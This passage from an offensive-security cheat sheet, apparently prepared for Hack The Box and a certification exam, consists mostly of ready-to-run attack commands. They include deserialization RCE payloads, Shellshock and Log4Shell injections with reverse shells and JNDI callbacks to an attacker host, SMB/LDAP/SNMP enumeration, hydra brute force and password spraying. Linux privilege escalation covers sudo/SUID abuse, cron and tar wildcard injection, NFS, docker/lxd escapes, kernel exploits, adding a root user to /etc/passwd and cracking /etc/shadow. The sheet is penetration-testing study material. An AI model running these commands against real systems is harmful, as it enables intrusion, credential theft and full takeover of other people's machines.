# 1. PHP, malicious serialized object (POP chain / phpggc)
#> If the app does unserialize() on controlled input, phpggc builds a gadget chain that runs commands
#- phpggc Monolog/RCE1 system id : builds a gadget chain (Monolog) that calls system("id")
#- -o payload.txt : saves the serialized object to a file
phpggc Monolog/RCE1 system id -o payload.txt

# 2. Python pickle, RCE at deserialization time (generate the payload)
#> pickle.loads() on untrusted data = RCE: `__reduce__` makes os.system run at deserialize time
python3 -c 'import pickle,os,base64;print(base64.b64encode(pickle.dumps(type("x",(object,),{"__reduce__":lambda s:(os.system,("id",))})())).decode())'

# 3. Node.js, node-serialize IIFE payload
#> node-serialize runs functions tagged `_$$ND_FUNC$$_`: an IIFE launches commands on deserialize
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}

# 4. Java, ysoserial for common gadget chains
#> On Java apps that deserialize objects, ysoserial generates the gadget chain (e.g. CommonsCollections) for RCE
#- java -jar ysoserial.jar CommonsCollections5 'id' : builds the serialized Java object that runs "id"
#- base64 -w0 : encodes the object as base64 on a single line (ready to send)
java -jar ysoserial.jar CommonsCollections5 'id' | base64 -w0
```

### 11.13 Known Web/Service Exploits (Shellshock, Log4Shell)
High-impact vulnerabilities frequently seen on easy/medium machines:
```bash
# 1. Shellshock (CVE-2014-6271), CGI bash injection via the User-Agent header
#> Old CGI scripts pass headers to bash: the string `() { :; };` injects and runs the trailing command
#- curl -H 'User-Agent: ...' : sends the malicious header (the CGI script passes it to bash and runs the command)
curl -H 'User-Agent: () { :; }; echo; /bin/bash -c "id"' http://$DOMAIN/cgi-bin/<script>.sh

# 2. Shellshock, reverse shell
#> Same bug but launches a reverse shell: set nc listening and get access to the server
#- -H 'User-Agent: ...bash -i >& /dev/tcp/...' : same vector but the command opens a reverse shell back to you
curl -H 'User-Agent: () { :; }; /bin/bash -c "bash -i >& /dev/tcp/'$TUN0'/'$LPORT' 0>&1"' http://$DOMAIN/cgi-bin/status

# 3. Log4Shell (CVE-2021-44228), JNDI injection in input fields/headers
#> Java app with Log4j: if a logged input contains `${jndi:...}`, the server downloads and runs your class
${jndi:ldap://$TUN0:1389/a}
# start the exploit server: java -jar JNDIExploit.jar -i $TUN0 -p 8888

# 4. Log4Shell, common payload in User-Agent / X-Forwarded-For
#> Put the JNDI payload in headers the app logs; the LDAP callback leads to command execution
#- -H 'X-Api-Version: ${jndi:ldap://...}' : plants the JNDI payload in a header the app logs with Log4j
curl http://$DOMAIN/ -H 'X-Api-Version: ${jndi:ldap://'$TUN0':1389/Basic/Command/Base64/<b64cmd>}'

# 5. Search for public exploits for the identified service/version
#> Always: once you've identified the exact version of a service, look for a ready PoC before going manual
#- searchsploit <service> <version> : searches the local Exploit-DB database for exploits matching that service/version
searchsploit <service> <version>
```

---

## 12. Extended Service Enumeration & Brute Force

In-depth enumeration of classic network services (SMB, RPC, LDAP, SNMP, NFS) and password attacks, essential both on HTB and on the exam (SMB null-session phase).

### 12.1 SMB, In-Depth Enumeration
Complete looting of shares, users and policy via SMB/RPC:
```bash
# 1. netexec, null session, guest and signature/signing check
#> First move with no credentials: lists shares and, with rid-brute, recovers the domain's users
#- -u '' -p '' : empty credentials (null session); 'guest' tries the guest account
#- --shares : lists the shares and access permissions
#- --users --rid-brute : recovers users by cycling RIDs (even without a direct listing)
netexec smb $IP -u '' -p '' --shares
netexec smb $IP -u 'guest' -p '' --shares
netexec smb $IP -u '' -p '' --users --rid-brute

# 2. smbmap, read/write permissions on shares
#> Shows at a glance where you have READ/WRITE: a writable share is often the way in
#- -H $IP : target host; -u/-p user and password (null = anonymous session)
#- -R : recursively lists the shares' content
#- --depth 5 : maximum recursion depth
smbmap -H $IP -u null -p ''
smbmap -H $IP -u '$USER' -p '$PASS' -R --depth 5

# 3. smbclient, anonymous access, listing and recursive extraction
#> Download the whole content of readable shares in bulk: look for configs, backups and credentials in the files
#- -L //$IP : lists the available shares
#- -N : no password (anonymous access)
#- -c 'recurse ON; prompt OFF; mget *' : batch commands — recursive, no confirmations, download everything
smbclient -L //$IP -N
smbclient //$IP/Shares -N -c 'recurse ON; prompt OFF; mget *'

# 4. enum4linux-ng, all-in-one enumeration (users, groups, policy, shares)
#> One single command gathering users, groups, password policy and shares: a full SMB overview
#- -A : runs all checks (users, groups, shares, policy)
enum4linux-ng -A $IP

# 5. rpcclient, enumeration via null session
#> Via MS-RPC (even anonymous) extract the domain's user and group lists, to use for spraying/roasting
#- -U '' -N : empty user and no password (null session)
#- -c '<command>' : runs an rpcclient command (enumdomusers/querydispinfo/enumdomgroups) and exits
rpcclient -U '' -N $IP -c 'enumdomusers'
rpcclient -U '' -N $IP -c 'querydispinfo'
rpcclient -U '' -N $IP -c 'enumdomgroups'
```

### 12.2 LDAP / Active Directory from Linux
Domain enumeration from a Linux attacker machine:
```bash
# 1. Naming context and anonymous bind
#> Gets the domain's base DN (e.g. DC=eh,DC=local), needed for every subsequent LDAP query
#- -x : simple authentication (anonymous here)
#- -H ldap://$IP : LDAP server URI
#- -s base namingcontexts : reads only the root entry to get the naming contexts
ldapsearch -x -H ldap://$IP -s base namingcontexts

# 2. Full tree dump (anonymous or with credentials)
#> Downloads the whole AD tree: users, groups and often passwords in the description/info fields
#- -b "DC=...": base DN to start the search from
#- -D '<user>' -w '<pass>' : authenticated bind with user and password
ldapsearch -x -H ldap://$IP -b "DC=domain,DC=local"
ldapsearch -x -H ldap://$IP -D '$USER@$DOMAIN' -w '$PASS' -b "DC=domain,DC=local"

# 3. netexec LDAP, users, descriptions and passwords in description fields
#> Lists users and, with get-desc-users, reads descriptions: it happens to find cleartext passwords there
#- --users : lists the domain users
#- -M get-desc-users : module that reads each user's description field
netexec ldap $IP -u '$USER' -p '$PASS' --users
netexec ldap $IP -u '$USER' -p '$PASS' -M get-desc-users

# 4. Kerberos user enumeration without credentials (kerbrute)
#> With no credentials at all, check which usernames exist in the domain by querying Kerberos (quiet)
#- userenum : user-enumeration mode; -d domain; --dc the Domain Controller IP
#- <wordlist> : list of usernames to try against Kerberos
kerbrute userenum -d $DOMAIN --dc $IP /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt

# 5. BloodHound ingestion from Linux (rusthound-ce / bloodhound-python)
#> Collects the domain graph to load into BloodHound: so you find the shortest path to Domain Admin
#- rusthound-ce -i $IP -d $DOMAIN -z : Rust collector; -z zips the output
#- bloodhound-python -ns $IP -c all --zip : -ns the DNS/DC, -c all collects everything, --zip compresses
rusthound-ce -i $IP -u '$USER' -p '$PASS' -d $DOMAIN -z
bloodhound-python -u '$USER' -p '$PASS' -d $DOMAIN -ns $IP -c all --zip
```

### 12.3 SNMP
Extracting system information via SNMP (UDP 161):
```bash
# 1. Brute force the community string
#> The community string is like an SNMP password: guess it (often 'public') to unlock every query
#- onesixtyone -c <file> : tries the community strings in the file against the host
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt $IP

# 2. Full MIB tree walk (community 'public')
#> Dumps everything SNMP exposes: processes with their arguments (sometimes passwords), users, software, network
#- -v2c : SNMP protocol version 2c
#- -c public : community string used to authenticate
snmpwalk -v2c -c public $IP

# 3. Targeted extraction: processes, users, software, ports, commands
#> Query only the useful branches: running process arguments often hide credentials
#- <OID> : the specific MIB branch to query (users, running processes, etc.)
#- snmpbulkwalk : like snmpwalk but uses bulk requests (faster on large trees)
snmpwalk -v2c -c public $IP 1.3.6.1.4.1.77.1.2.25   # users
snmpwalk -v2c -c public $IP 1.3.6.1.2.1.25.4.2.1.2  # running processes
snmpbulkwalk -v2c -c public $IP
```

### 12.4 NFS
Mounting and escalation via exported NFS shares:
```bash
# 1. List available exports
#> Shows which folders the NFS server shares and under what restrictions: the starting point
#- showmount -e $IP : shows the NFS server's export list (-e)
showmount -e $IP

# 2. Mount the share (without lock)
#> Mount the share locally and browse it like a folder: look for SSH keys, backups and sensitive files
#- mount -t nfs : mounts an NFS-type filesystem
#- -o nolock : disables file locking (avoids issues if the lockd service doesn't respond)
sudo mkdir -p /mnt/nfs && sudo mount -t nfs -o nolock $IP:/share /mnt/nfs

# 3. Check for no_root_squash (see section 13.4 for the escalation)
#> If the export has no_root_squash, your local root is also root on the share: opens up the privesc (see 13.4)
#- cat /etc/exports : shows the export options (look for no_root_squash); ls -la the share permissions
cat /etc/exports 2>/dev/null; ls -la /mnt/nfs
```

### 12.5 Credential Brute Force
Password attacks on network services and web forms:
```bash
# 1. SSH
#> Brute force a known user's password over SSH: only use this once you already have a valid username
#- -l $USER : single username (-L <file> for a list)
#- -P <wordlist> : password list to try
#- ssh://$IP : service and target
hydra -l $USER -P /usr/share/wordlists/rockyou.txt ssh://$IP

# 2. FTP
#> Tries a list of users × passwords on FTP: useful if anonymous is closed but the service is exposed
#- -L users.txt : list of usernames to try
#- ftp://$IP : target FTP service
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ftp://$IP

# 3. HTTP POST form (adapt parameters and the failure string)
#> Brute forces a login form: the final string ("Invalid") tells hydra how to recognize a failure
#- http-post-form "<path>:<body>:<fail>" : path, POST body (^USER^/^PASS^) and the failure string
hydra -l admin -P /usr/share/wordlists/rockyou.txt $IP http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"

# 4. HTTP Basic Auth
#> Attacks the browser's Basic auth popup; `-f` stops at the first success
#- -f : stops at the first valid login found
#- http-get / : attacks Basic auth on the given path
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt -f $IP http-get /

# 5. SMB/WinRM password spraying (one password across many users)
#> A single common password across every user: avoids the lockouts a classic brute force would cause
#- -u users.txt -p 'Winter2024!' : tries the single password against each user in the file
#- --continue-on-success : doesn't stop at the first success (finds every user with that password)
netexec smb $IP -u users.txt -p 'Winter2024!' --continue-on-success
```

---

## 13. Privilege Escalation, Extended Arsenal

Linux privilege escalation vectors beyond the Quick Wins in section 7: concrete techniques and known CVEs exploitable on easy/medium machines.

### 13.1 Sudo & GTFOBins (common patterns)
Abusing binaries runnable via sudo (always check GTFOBins for the specific binary):
```bash
# 1. Map what you can run as root
#> ALWAYS the first privesc command: lists the binaries runnable via sudo, often the fastest path to root
#- sudo -l : lists your user's sudo rules (what you can run and whether a password is needed)
sudo -l

# 2. Direct shells from common binaries
#> If you can run one of these as root, it opens a root shell: check yours on GTFOBins
#- vim -c ':!/bin/sh' : runs a shell command from inside vim; less/find/awk/env/python3 do the same
#- find . -exec /bin/sh \; -quit : uses the -exec action to launch a shell, then stops (-quit)
#- awk 'BEGIN{system(...)}' : runs a system command at the start of the awk script
sudo vim -c ':!/bin/sh'
sudo less /etc/profile   # then: !/bin/sh
sudo find . -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo env /bin/sh
sudo python3 -c 'import os;os.system("/bin/sh")'

# 3. LD_PRELOAD / LD_LIBRARY_PATH if present in env_keep
#> If sudo preserves LD_PRELOAD, load a library of yours that runs as root when the binary starts
#- LD_PRELOAD=/tmp/shell.so : forces your library to load before the binary run via sudo
sudo LD_PRELOAD=/tmp/shell.so <binary>

# 4. Sudo < 1.9.5p2, Baron Samedit (CVE-2021-3156) heap overflow
#> A bug in sudo itself: on vulnerable versions it gives root to anyone, with no special sudo rules needed
#- sudoedit -s '\' <long arg> : -s enables shell mode; the malformed argument triggers the heap overflow
sudoedit -s '\' $(python3 -c 'print("A"*1000)')   # vulnerable if it crashes/segfaults
```

### 13.2 Advanced SUID/SGID & Capabilities
Finding and exploiting SUID binaries and dangerous capabilities:
```bash
# 1. Find every SUID/SGID binary
#> SUID binaries run as the owner (often root): look for non-standard ones and check them against GTFOBins
#- -perm -4000 : finds files with the SUID bit (4000 in octal)
#- -perm -2000 : finds files with the SGID bit (2000 in octal)
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null

# 2. Dangerous capabilities (cap_setuid, cap_dac_read_search)
#> Modern alternative to SUID: a capability like cap_setuid on python/perl is enough to become root
#- getcap -r / : recursively searches from / for binaries with capabilities set
getcap -r / 2>/dev/null

# 3. Exploiting cap_setuid on python/perl
#> If the binary has cap_setuid, set UID 0 and open a root shell directly
#- os.setuid(0) : sets the UID to 0 (root) using the binary's cap_setuid capability
/usr/bin/python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'

# 4. cap_dac_read_search, read any file (e.g. /etc/shadow)
# use the binary that has the capability to exfiltrate protected files
```

### 13.3 Cron, PATH Hijacking & Wildcard Injection
Abusing scheduled jobs and unquoted wildcards:
```bash
# 1. Enumerate system and user cron
#> Look for scheduled jobs running as root: a writable script or a weak path is guaranteed privesc
#- cat /etc/crontab : shows the system jobs; ls -la /etc/cron.* the cron folders; crontab -l the user's crontab
cat /etc/crontab; ls -la /etc/cron.*; crontab -l

# 2. Real-time process monitoring (catch hidden cron) with pspy
#> Without being root, see the processes/cron jobs that start: reveals scheduled jobs not listed in crontab
#- ./pspy64 : monitors processes and cron in real time with no privileges needed
./pspy64

# 3. PATH hijacking, if a root script calls a binary without an absolute path
#> If a root job calls a command with no absolute path, put your own binary first in PATH and run it as root
#- echo ... > /tmp/<binary>; chmod +x : creates a fake binary with the name the root job expects
#- export PATH=/tmp:$PATH : puts /tmp first in PATH, so your binary is found instead of the real one
echo -e '#!/bin/bash\nchmod +s /bin/bash' > /tmp/<binary>; chmod +x /tmp/<binary>; export PATH=/tmp:$PATH

# 4. Wildcard injection with tar (a root script runs 'tar * ' in a writable dir)
#> If a root job does `tar *` in a writable folder, create option-named files that tar interprets as flags and run commands
#- files named '--checkpoint=1' and '--checkpoint-action=exec=...' : the * wildcard passes them to tar as options
#- checkpoint-action=exec=sh shell.sh : makes tar run your script at a checkpoint
echo 'chmod +s /bin/bash' > shell.sh
echo "" > '--checkpoint=1'
echo "" > '--checkpoint-action=exec=sh shell.sh'

# 5. Writable script run by root, inject a reverse shell
#> If you can write to a script launched by root, append a reverse shell and wait for it to run
#- echo '...' >> <script> : appends (>>) a reverse-shell line to the script run by root
echo 'bash -c "bash -i >& /dev/tcp/'$TUN0'/'$LPORT' 0>&1"' >> /path/writable_script.sh
```

### 13.4 NFS no_root_squash
Escalation via NFS exports with no_root_squash (root-owned SUID binary):
```bash
# 1. Confirm no_root_squash on the remote exports
#> With no_root_squash, root on your machine stays root inside the share: a necessary condition for this attack
#- showmount -e $IP : lists the exports; cat /etc/exports shows the options (look for no_root_squash)
showmount -e $IP; cat /etc/exports

# 2. Mount the share as attacker and create a root-owned SUID binary
#> As local root, create a SUID bash owned by root on the share: the victim will see it as root-owned SUID
#- mount -t nfs -o nolock : mounts the NFS share without file locking
#- chown root:root + chmod +s : makes the bash root-owned and sets its SUID bit
sudo mount -t nfs -o nolock $IP:/share /mnt/nfs
cp /bin/bash /mnt/nfs/rootbash && sudo chown root:root /mnt/nfs/rootbash && sudo chmod +s /mnt/nfs/rootbash

# 3. On the victim: run the SUID binary to get root
#> Run the SUID bash you just created with `-p` (preserves privileges) and get a root shell on the target
#- bash -p : keeps the effective privileges (doesn't drop them), giving a root shell thanks to the SUID bit
/share/rootbash -p
```

### 13.5 Docker / LXD / Containers
Escape and abuse of docker/lxd group membership:
```bash
# 1. Docker group, mount the host filesystem and become root
#> Being in the docker group = root: mount the whole host filesystem into the container and chroot as root
#- -v /:/mnt : mounts the host root at /mnt; --rm removes the container on exit; -it interactive
#- chroot /mnt sh : uses the host filesystem as root and opens a shell (you are root on the host)
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

# 2. Docker group, any local image
#> Same technique when there's no internet: reuse an image already present instead of downloading alpine
#- $(docker images -q | head -1) : uses the ID of the first image already present locally
docker run -v /:/mnt --rm -it $(docker images -q | head -1) chroot /mnt sh

# 3. LXD/LXC group, mount the host root into a privileged container
#> In the lxd group: start a privileged container with the host disk mounted inside and edit it as root
#- lxc init ... -c security.privileged=true : creates a privileged container (no UID isolation)
#- config device add ... source=/ path=/mnt/root recursive=true : mounts the host root into the container
lxc image import ./alpine.tar.gz --alias privesc
lxc init privesc r00t -c security.privileged=true
lxc config device add r00t host-root disk source=/ path=/mnt/root recursive=true
lxc start r00t && lxc exec r00t /bin/sh   # /mnt/root = host filesystem

# 4. Containers with dangerous capabilities or mounts, read the host /proc
```

### 13.6 Kernel & Known CVEs
Kernel/local root exploits common on dated machines:
```bash
# 1. PwnKit, polkit pkexec (CVE-2021-4034), universal one-shot
#> A bug in pkexec present for years in almost every distro: reliable root if the patch isn't applied
#- ./PwnKit : runs the compiled exploit; alternatively compile the source with gcc and run it
./PwnKit   # or gcc the exploit and run it

# 2. DirtyPipe (CVE-2022-0847), kernel 5.8-5.16, overwrites read-only files
#> A kernel flaw that lets you write to read-only files: use it to become root (e.g. via /etc/passwd)
#- ./dirtypipe /etc/passwd : the exploit overwrites the given read-only file (here injecting a root user)
./dirtypipe /etc/passwd   # inject a passwordless root user

# 3. Dirty COW (CVE-2016-5195), old kernels, copy-on-write race condition
#> Classic on dated kernels: a race condition in copy-on-write lets you overwrite root-owned files
#- gcc -pthread ... -lcrypt : compiles with thread support (the race) and the crypt library; then ./dc runs it
gcc -pthread dirtycow.c -o dc -lcrypt && ./dc

# 4. Check kernel version and search for an exploit
#> First of all: read the exact kernel version and check if a ready local exploit exists
#- uname -a : prints the kernel version and architecture
#- searchsploit linux kernel <ver> : searches for exploits for that kernel version (cut extracts the number)
uname -a; searchsploit linux kernel $(uname -r | cut -d- -f1)

# 5. Automated enumeration (confirm the vector before firing an exploit)
#> LinPEAS automatically highlights every privesc vector: use it to choose, not to fire exploits at random
#- ./linpeas.sh | tee linpeas.txt : runs LinPEAS, showing the output and saving a copy to a file
./linpeas.sh | tee linpeas.txt
```

### 13.7 Credential Hunting & Writable /etc/passwd
Hunting for local credentials and escalation via writable system files:
```bash
# 1. Recursive grep for passwords in config files and history
#> Reused credentials are the most common privesc: search for passwords in configs, sources and shell history
#- grep -r : recursive; -i case-insensitive; -E extended regex with the secret keywords
#- cat ~/.bash_history ~/.*_history : reads the shells' history files (they sometimes hold passwords)
grep -riE 'password|passwd|secret|api_key|token' /var/www /home /opt /etc 2>/dev/null
cat ~/.bash_history ~/.*_history 2>/dev/null

# 2. Private SSH keys left lying around
#> A found private key lets you log in as another user (maybe root) over SSH with no password
#- find / -name 'id_rsa*' -o -name 'id_ed25519*' : searches for the usual SSH private-key names (-o = OR)
find / -name 'id_rsa*' -o -name 'id_ed25519*' 2>/dev/null

# 3. Writable /etc/passwd, add a root user with a known password
#> If /etc/passwd is writable, add a user with UID 0 and a known password: become root with a `su`
#- openssl passwd -1 -salt htb : generates an MD5-crypt hash (compatible with /etc/passwd) with a fixed salt
#- echo '...:0:0:...' >> /etc/passwd : appends a user line with UID/GID 0 (equivalent to root)
openssl passwd -1 -salt htb Password123   # generate the hash
echo 'hacker:<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd && su hacker

# 4. Readable /etc/shadow, extract and crack root's hash
#> If you can read /etc/shadow, merge passwd+shadow and crack root's hash offline with rockyou
#- unshadow /etc/passwd /etc/shadow : merges the two files into the format john can crack
#- john --wordlist=<file> : cracks the resulting hash with the wordlist
cat /etc/shadow; unshadow /etc/passwd /etc/shadow > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

---

## 🔗 Key External Resources

- 🐚 **Reverse Shell Generator**: [RevShells](https://www.revshells.com/)
- 🛠️ **SUID & Sudo Exploits**: [GTFOBins](https://gtfobins.github.io/)
- 📚 **In-Depth Linux Methodology**: [HackTricks Linux](https://book.hacktricks.xyz/linux-hardening/privilege-escalation)
- 💉 **Web & Injection Payloads**: [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- 🔍 **Exploit & PoC Search**: [Exploit-DB](https://www.exploit-db.com/)
- 🧙‍♂️ **Decoding & Crypto**: [CyberChef](https://gchq.github.io/CyberChef/)
